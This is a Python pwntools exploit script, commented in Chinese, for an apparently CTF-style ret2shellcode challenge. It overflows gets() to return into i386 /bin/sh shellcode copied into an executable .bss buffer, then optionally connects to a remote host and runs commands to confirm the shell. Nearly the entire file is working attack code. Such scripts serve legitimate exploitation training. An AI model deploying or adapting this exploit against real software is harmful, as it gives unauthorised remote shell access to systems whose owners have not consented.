#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2shellcode —— 把 shellcode 拷贝到可执行缓冲区后劫持控制流。

赛题条件（32 位 / Partial RELRO / 无 Canary / 无 PIE）：
    main() 中 gets(buf) 溢出；
    随后 strncpy(buf2, buf, 0x64) 把输入复制到 .bss 中的 buf2（0x804a080）。
    原始二进制是 2009 年前后编译的，GNU_STACK 为 RWE，作者预期 buf2 所在数据段可执行。

现代内核（>= 5.x）的行为变化：
    ELF 装载器只按 PT_LOAD 段的 p_flags 设置页权限，本项目原始二进制的
    数据段是 RW（非 RWE），因此把 shellcode 放进 buf2 会触发 NX。
    解决办法见同目录 patch_rwx.py：把数据段 p_flags 补上 PF_X（等价于老 ld 的
    “数据段可执行”行为），并在报告中如实记录。补丁后本脚本可直接打穿。

运行前提：
    python3 + pwntools；32 位运行库。
用法：
    python3 exp_ret2shellcode.py
"""
from pathlib import Path
import os
import sys
import time

from pwn import *

HERE = Path(__file__).resolve().parent
# 原始二进制在现代内核上 .bss 为 RW（不可执行），先运行 patch_rwx.py 生成 RWE 版本
BIN = HERE / "ret2shellcode_rwx"
BIN_FALLBACK = HERE / "ret2shellcode"

context.clear(arch="i386")
context.log_level = os.environ.get("LOG", "info")

OFFSET = 112          # 与 ret2text 同一编译模板：0x6c + 4
BUF2 = 0x0804A080     # strncpy 的目标缓冲区（.bss）


def start():
    if args.REMOTE:
        return remote(args.HOST or "127.0.0.1", int(args.PORT or 9999))
    if not BIN.exists():
        log.warning("未找到 ret2shellcode_rwx，先执行 patch_rwx.py")
        return process(str(BIN_FALLBACK), cwd=str(HERE))
    return process(str(BIN), cwd=str(HERE))


def get_shell(io):
    time.sleep(1.0)  # 等待目标真正进入 shell，避免把后续命令送进上一次 gets 的缓冲区
    if args.INTERACTIVE:
        io.interactive()
        return
    cmd = args.CMD or "id; whoami; pwd"
    io.sendline(cmd.encode() + b"; echo __PWNED__; exit")
    # 看到标记就立即停止接收，避免目标继续阻塞（有些题拿 shell 后主程序还在 read）
    out = b""
    while True:
        try:
            chunk = io.recv(timeout=3)
        except EOFError:
            break
        if not chunk:
            break
        out += chunk
        if b"__PWNED__" in out:
            break
    sys.stdout.write(out.decode(errors="replace"))
    if b"__PWNED__" not in out:
        log.failure("未拿到 shell（未观察到 __PWNED__ 标记）")
        sys.exit(1)
    log.success("成功拿到 shell，命令回显如上")


def main():
    sc = asm(shellcraft.i386.linux.sh())
    assert b"\n" not in sc, "shellcode 中不能含换行，否则 gets 会截断"
    log.info(f"shellcode 长度 = {len(sc)} bytes, 跳转目标 buf2 = {hex(BUF2)}")

    # shellcode 放在缓冲区起始处，strncpy 会把它完整复制到 buf2
    payload = sc.ljust(OFFSET, b"\x90") + p32(BUF2)
    assert b"\n" not in payload

    io = start()
    io.recvuntil(b"!!!")
    io.sendline(payload)
    get_shell(io)


if __name__ == "__main__":
    main()
